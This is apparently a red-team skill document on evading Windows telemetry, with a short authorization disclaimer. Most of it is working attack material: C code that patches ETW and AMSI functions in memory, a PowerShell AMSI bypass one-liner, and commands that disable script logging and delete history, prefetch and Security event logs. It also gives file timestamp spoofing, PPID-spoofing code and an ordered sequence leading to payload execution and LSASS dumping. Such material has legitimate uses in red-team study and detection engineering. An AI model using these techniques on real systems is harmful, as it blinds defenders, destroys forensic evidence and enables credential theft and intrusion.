# Telemetry Blinding: ETW / AMSI / Anti-Forensics

> Authorized red team / adversary emulation / testing of your own products only; prohibited against unauthorized targets.

An EDR's detection capability depends heavily on two telemetry pipelines: ETW (Event Tracing for Windows) and AMSI (Antimalware Scan Interface).
This document summarizes red-team countermeasures against these two pipelines, and adds anti-forensics combinations such as Sysmon / PowerShell logging / timestamp spoofing.

MITRE ATT&CK mapping: T1562.001 / T1562.002 / T1562.006 / T1070 / T1027.

## 1. ETW Internal Structure

ETW is Windows' built-in high-performance event tracing framework; EDRs use it for "lightweight kernel telemetry".
Providers of most concern to red teams:

| Provider GUID | Name | Used by |
|--------------|------|--------|
| `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}` | Microsoft-Windows-Threat-Intelligence (ETW-TI) | Defender, MDE, third-party EDRs |
| `{A0C1853B-5C40-4B15-8766-3CF1C58F985A}` | Microsoft-Antimalware-Scan-Interface | Defender AMSI reporting |
| `{22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}` | Microsoft-Windows-Kernel-Process | Basic process / thread events |
| `{2839FF94-8F12-4E1B-82E3-AF7AF77A450F}` | Microsoft-Windows-DotNETRuntime | .NET loading, JIT |
| `{E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4}` | .NET CLR | CLR startup |

### Key User-Mode APIs

| API | DLL | Purpose |
|-----|-----|------|
| `EtwEventWrite` | `ntdll.dll` | Writes events (most commonly used) |
| `EtwEventWriteFull` | `ntdll.dll` | Events with an activity ID |
| `EtwEventWriteEx` | `ntdll.dll` | Extended version |
| `NtTraceEvent` | `ntdll.dll` | Underlying implementation of EtwEventWrite |
| `NtTraceControl` | `ntdll.dll` | Controls trace sessions (start/stop/query providers) |
| `EtwEventEnabled` | `ntdll.dll` | Whether the provider is enabled |
| `EtwEventRegister` | `ntdll.dll` | Registers a provider |

### Call Chain

```text
应用代码 EventWrite(...)
  → 微软封装 (TraceLogging API)
  → ntdll!EtwEventWrite[Full|Ex]
  → ntdll!NtTraceEvent (syscall)
  → nt!NtTraceEvent (内核)
  → 内核 ETW core → 消费端（EDR 用户态进程订阅 session）
```

## 2. Three ETW Patching Methods

### Method A: EtwEventWrite Head Patch

Modify the entry point of `ntdll!EtwEventWrite` directly so that it immediately returns success:

```text
原始：
  4C 8B DC                 mov r11, rsp
  48 81 EC 88 00 00 00     sub rsp, 88h
  ...

patch 后（x64）：
  33 C0                    xor eax, eax       ; STATUS_SUCCESS = 0
  C3                       ret
```

C code:

```c
#include <windows.h>

BOOL PatchEtwEventWrite(void) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return FALSE;

    FARPROC pEtw = GetProcAddress(hNtdll, "EtwEventWrite");
    if (!pEtw) return FALSE;

    BYTE patch[] = { 0x33, 0xC0, 0xC3 };   // xor eax,eax; ret
    DWORD oldProt = 0;

    // 注意：VirtualProtect 自身可能被 hook -> 用 indirect syscall 版本
    if (!VirtualProtect(pEtw, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt))
        return FALSE;

    memcpy(pEtw, patch, sizeof(patch));

    VirtualProtect(pEtw, sizeof(patch), oldProt, &oldProt);
    return TRUE;
}
```

**OPSEC warning**: Writing to ntdll memory itself is a source of `ALPC_MODIFY_PROCESS` / `PROTECTVM` events monitored by ETW-TI.
You must **first use an indirect syscall + bypass the NtProtectVirtualMemory hook, and only then patch**; 
otherwise the EDR will already have received an alert before the patch takes effect.

### Method B: EtwEventEnabled Always-False

More stealthy: do not modify `EtwEventWrite`; instead make `EtwEventEnabled` always return FALSE.
The application itself then decides "the provider is not enabled" -> does not call `EtwEventWrite`, which is friendlier to memory hash integrity checks (many EDRs verify the `EtwEventWrite` bytes).

```c
// EtwEventEnabled 通常返回 BOOLEAN (1 byte)
BYTE patch[] = { 0x32, 0xC0, 0xC3 };   // xor al,al; ret
```

### Method C: NtTraceControl to Turn Off the Provider

Use a syscall to directly close the EDR session (intrusive, but does not modify ntdll bytes):

```c
// NtTraceControl(EtwpStopTrace, ...)
// 需要 SeSystemProfilePrivilege 或更高
// 适用于 Local Admin + UAC bypass 后
```

In practice this is rarely used, because:

- Closing the session itself triggers an "ETW provider stopped" event that is sensed through another pipeline
- It requires high privileges

### Method D: Kernel-Mode ETW Patch (only when BYOVD/kernel read-write access is already available)

```text
nt!EtwpEventTracingProviderEnableInfo
nt!EtwThreatIntProvRegHandle
直接置 0 让所有 ETW-TI 事件被丢弃
```

This belongs to the BYOVD stage of attack-chain and is not covered in depth in this skill.

## 3. AMSI Bypass

AMSI is the interface Windows provides to PowerShell / .NET / WMI / VBA for antivirus scanning before scripts are executed.
Red teams most often encounter PowerShell + AMSI.

### Classic AmsiScanBuffer Patch

```c
// amsi.dll!AmsiScanBuffer 入口写：
//   mov eax, 0x80070057     ; E_INVALIDARG
//   ret 4                    ; (32位) 或 ret (64位)

BOOL PatchAmsi(void) {
    HMODULE h = LoadLibraryA("amsi.dll");
    if (!h) return FALSE;
    FARPROC p = GetProcAddress(h, "AmsiScanBuffer");
    if (!p) return FALSE;

    BYTE patch64[] = {
        0xB8, 0x57, 0x00, 0x07, 0x80,   // mov eax, 0x80070057
        0xC3                              // ret
    };
    DWORD old = 0;
    VirtualProtect(p, sizeof(patch64), PAGE_EXECUTE_READWRITE, &old);
    memcpy(p, patch64, sizeof(patch64));
    VirtualProtect(p, sizeof(patch64), old, &old);
    return TRUE;
}
```

PowerShell one-liner version (for detection-countermeasure reference only; itself signatured / blocked by Defender):

```powershell
# 概念演示——真实环境必须配合混淆 / HWBP
[Ref].Assembly.GetType('System.Management.Automation.'+$([char]65+'msi'+'Utils')).GetField($([char]97+'msiInitFailed'),'NonPublic,Static').SetValue($null,$true)
```

### Advanced Approach 1: Hardware Breakpoint AMSI Bypass

Do not modify amsi.dll memory (does not trigger integrity scans):

1. AddVectoredExceptionHandler
2. Set `DR0` at the `AmsiScanBuffer` entry point
3. When the VEH fires, set `RAX = 0x80070057`, `RIP = address of the ret instruction`, `RSP += 8`
4. ContinueExecution

Shares the same infrastructure as the HWBP Blindside in unhook-techniques.md; the VEH can be reused.

### Advanced Approach 2: Corrupt AmsiContext / AmsiSession

Construct a malformed `AmsiContext` structure so that `AmsiScanBuffer` fails its internal validation and returns success early:

```text
// AmsiContext 头部应该是 "AMSI" 魔数
// 改成 "XXXX" → AmsiScanBuffer 内部校验失败但返回 S_OK + AMSI_RESULT_CLEAN
```

### Advanced Approach 3: Reflectively Load a Copy of amsi.dll

Do not use the system amsi.dll; reflectively load a clean copy into your own process and redirect the PowerShell engine's calls to AMSI.
Suitable for advanced EDRs that already intercept PowerShell.exe startup at load time.

## 4. Anti-Forensics: Erasing Traces

### Disabling PowerShell ScriptBlock Logging

```powershell
# 注册表（需管理员）
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' `
    -Name 'EnableScriptBlockLogging' -Value 0 -Force

Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging' `
    -Name 'EnableModuleLogging' -Value 0 -Force

Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription' `
    -Name 'EnableTranscripting' -Value 0 -Force

# Group Policy 路径：
# Computer Configuration → Administrative Templates → Windows Components →
#   Windows PowerShell → Turn on PowerShell Script Block Logging = Disabled
```

### Clearing PowerShell History

```powershell
# 当前会话
Clear-History
# 持久化 history (PSReadLine)
Remove-Item (Get-PSReadLineOption).HistorySavePath -Force -ErrorAction SilentlyContinue
```

### Clearing Prefetch

```powershell
# 需要 SYSTEM
Remove-Item 'C:\Windows\Prefetch\implant*.pf' -Force
# 整体清空（动作大，慎用）
# Remove-Item 'C:\Windows\Prefetch\*.pf' -Force
```

### Clearing ETL Logs

```powershell
# 停 session 后删 etl
logman stop "EventLog-Security" -ets
Remove-Item 'C:\Windows\System32\winevt\Logs\Security.evtx' -Force -ErrorAction SilentlyContinue
# 注意：直接删 .evtx 会被 Event Log Service 重新创建并写入 "log cleared" 事件 (Event ID 1102)
# 更隐蔽：内存中 patch wevtsvc.dll 的 EventLog API（属于 T1070.001）
```

### Timestamp Spoofing (T1070.006)

```powershell
$f = 'C:\Windows\Temp\implant.dll'
$ref = 'C:\Windows\System32\notepad.exe'
(Get-Item $f).CreationTime   = (Get-Item $ref).CreationTime
(Get-Item $f).LastWriteTime  = (Get-Item $ref).LastWriteTime
(Get-Item $f).LastAccessTime = (Get-Item $ref).LastAccessTime
```

## 5. Sysmon Monitoring Evasion

Sysmon is the most common free telemetry tool in the community (many enterprises use the olaf configuration).
Key events:

| Event ID | Meaning |
|----------|------|
| 1 | ProcessCreate (including PPID, CommandLine, Hash) |
| 7 | ImageLoad (DLL loading) |
| 8 | CreateRemoteThread |
| 10 | ProcessAccess (OpenProcess) |
| 11 | FileCreate |
| 12/13/14 | Registry |
| 22 | DNS Query |
| 25 | ProcessTampering (image hollowing) |

### Evasion Ideas

1. **Do not create new processes** - operate entirely inside an already-injected process, avoiding Event ID 1
2. **PPID Spoofing** - use `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS)` to set the PPID to `explorer.exe`, so that Sysmon ProcessCreate looks legitimate

```c
STARTUPINFOEX si = {0};
PROCESS_INFORMATION pi = {0};
SIZE_T size = 0;
HANDLE hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, g_explorerPid);

si.StartupInfo.cb = sizeof(STARTUPINFOEX);
InitializeProcThreadAttributeList(NULL, 1, 0, &size);
si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, size);
InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &size);
UpdateProcThreadAttribute(si.lpAttributeList, 0,
    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &hParent, sizeof(HANDLE), NULL, NULL);

CreateProcessW(L"C:\\Windows\\System32\\notepad.exe", NULL, NULL, NULL, FALSE,
    EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi);
```

3. **Unbacked memory + do not touch the image** - newer Sysmon versions already capture Process Hollowing via Event ID 25.
   Prefer newer techniques such as **module stomping** (overwriting a section of an already-loaded legitimate DLL) or **dirty vanity**,
   combined with PPID spoofing
4. **No remote threads** - avoid Event ID 8; use `NtCreateThreadEx` within your own process for execution / APC / Early Bird APC
5. **DNS over DoH / HTTPS** - avoid Event ID 22

## 6. Call Stack Spoofing + Timestamps to Make Events Look Like Legitimate Software

Even when ProcessCreate cannot be avoided (for example, some scenarios require spawning a child), you can:

- Change the CommandLine to a format resembling that of legitimate software
- Spoof the PPID to services.exe (disguised as a service started by SCM)
- Modify the Image hash seen by ImageLoad: place implant code into the memory space of a signed DLL via module stomping
- Combine with CallStackSpoofer: even with EnableCallTracing enabled, Sysmon cannot see implant frames

## 7. Practical OPSEC: Order of Operations

**If the order is wrong, the EDR receives an alert first**, causing subsequent actions to be cut off directly.

Correct order:

```text
1. AMSI bypass (HWBP 优先，避免写 amsi.dll)
   ─── 让 .NET / PowerShell 装载 implant 时不被扫
2. ETW patch (先 patch EtwEventWrite，再做任何 syscall)
   ─── 关掉自身后续动作的遥测
3. NtProtectVirtualMemory 用 indirect syscall 调用
   ─── 准备好"安全的"内存权限切换通道
4. Unhook ntdll (Peruns Fart) 或 enable indirect syscall
   ─── 抹掉用户态 hook
5. Call stack spoof setup
   ─── 准备好之后所有 syscall 的伪栈
6. 实际 payload 执行 (注入 / 横向 / dump LSASS)
7. 清痕迹 (PowerShell history / Prefetch / 时间戳)
```

Example of the wrong order:

```text
❌ 先 unhook ntdll → ETW-TI 立即上报 PROTECTVM + module modification → SOC 已经收到告警
❌ 先 dump LSASS → AMSI / ETW 都还没压 → 高置信 T1003.001 告警
✅ AMSI → ETW → unhook → spoof → payload
```

## References

- ETW Threat Intelligence Provider: <https://learn.microsoft.com/en-us/windows/win32/etw/event-tracing-portal>
- ETW Patching overview: <https://www.mdsec.co.uk/2020/03/hiding-your-net-etw/>
- AMSI Bypass collection: <https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell>
- Sysmon olaf configuration: <https://github.com/olafhartong/sysmon-modular>
- PPID Spoofing: <https://blog.didierstevens.com/2017/03/20/>
- Ekko sleep mask: <https://github.com/Cracked5pider/Ekko>
- Foliage sleep obfuscation: <https://github.com/SecIdiot/FOLIAGE>
- MITRE T1562.002 (Disable Windows Event Logging): <https://attack.mitre.org/techniques/T1562/002/>
- MITRE T1562.006 (Indicator Blocking): <https://attack.mitre.org/techniques/T1562/006/>
- MITRE T1070 (Indicator Removal): <https://attack.mitre.org/techniques/T1070/>

## Routing Callback

After completing this trio (hook survey -> unhook -> telemetry blinding), return to `SKILL.md` Step 5 to validate in the sandbox,
then proceed to the next stage following the initial access and lateral movement chapters in `attack-chain/`.
